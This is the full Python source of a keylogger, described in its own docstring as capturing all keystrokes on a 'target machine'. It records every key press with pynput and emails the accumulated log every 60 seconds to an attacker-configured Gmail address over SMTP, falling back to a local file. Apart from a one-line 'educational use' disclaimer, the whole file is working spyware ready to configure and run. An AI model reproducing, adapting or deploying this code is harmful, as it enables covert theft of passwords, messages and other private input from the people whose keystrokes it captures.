#!/usr/bin/env python3
"""
Remote Keylogger
================
Captures all keystrokes on the target machine and emails
them to the attacker at a configurable interval.

Features:
  - Logs all keystrokes including special keys
  - Emails log at defined intervals (default: 60 seconds)
  - Works on Windows and Linux
  - Runs silently in the background

Usage:
    python keylogger.py

    Configure EMAIL settings below before running.

Requirements:
    pip install pynput

⚠️  FOR EDUCATIONAL USE IN LAB ENVIRONMENTS ONLY
"""

import pynput.keyboard
import threading
import smtplib
import time
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from datetime import datetime


# ── Email Configuration ─────────────────────────────────
EMAIL_ADDRESS  = "attacker@gmail.com"       # Your Gmail address
EMAIL_PASSWORD = "your_app_password_here"   # Gmail App Password (not main password)
TARGET_EMAIL   = "attacker@gmail.com"       # Where to send logs
SEND_INTERVAL  = 60                         # Send every N seconds
# ───────────────────────────────────────────────────────


# Global buffer to hold captured keystrokes
log_buffer = []
buffer_lock = threading.Lock()


def on_press(key):
    """Callback for every key press event."""
    global log_buffer

    try:
        # Regular character key
        char = key.char
    except AttributeError:
        # Special key — format nicely
        special_keys = {
            "Key.space":     " ",
            "Key.enter":     "\n[ENTER]\n",
            "Key.tab":       "[TAB]",
            "Key.backspace": "[BACKSPACE]",
            "Key.shift":     "[SHIFT]",
            "Key.ctrl_l":    "[CTRL]",
            "Key.alt_l":     "[ALT]",
            "Key.caps_lock": "[CAPS]",
            "Key.esc":       "[ESC]",
            "Key.delete":    "[DEL]",
        }
        char = special_keys.get(str(key), f"[{key}]")

    with buffer_lock:
        log_buffer.append(char)


def send_email(content):
    """Send the keystroke log via email using Gmail SMTP."""
    try:
        msg = MIMEMultipart()
        msg["From"]    = EMAIL_ADDRESS
        msg["To"]      = TARGET_EMAIL
        msg["Subject"] = f"[Keylogger] Log — {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"

        msg.attach(MIMEText(content, "plain"))

        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as server:
            server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
            server.sendmail(EMAIL_ADDRESS, TARGET_EMAIL, msg.as_string())

        print(f"[+] Log sent via email at {datetime.now().strftime('%H:%M:%S')}")

    except Exception as e:
        print(f"[!] Email error: {e}")
        # Fallback: save to file if email fails
        with open("keylog_backup.txt", "a") as f:
            f.write(content)


def send_log_periodically():
    """Thread: sends keystroke buffer via email every SEND_INTERVAL seconds."""
    global log_buffer

    while True:
        time.sleep(SEND_INTERVAL)

        with buffer_lock:
            if log_buffer:
                # Join all captured characters into one string
                log_content = "".join(log_buffer)
                log_buffer = []  # Clear buffer
                send_email(log_content)
            else:
                print("[*] Buffer empty — nothing to send")


def main():
    print("[*] Keylogger started")
    print(f"[*] Sending logs every {SEND_INTERVAL} seconds\n")

    # Start email sender thread (daemon = stops when main thread stops)
    email_thread = threading.Thread(target=send_log_periodically, daemon=True)
    email_thread.start()

    # Start keyboard listener — blocks until stopped
    with pynput.keyboard.Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    main()
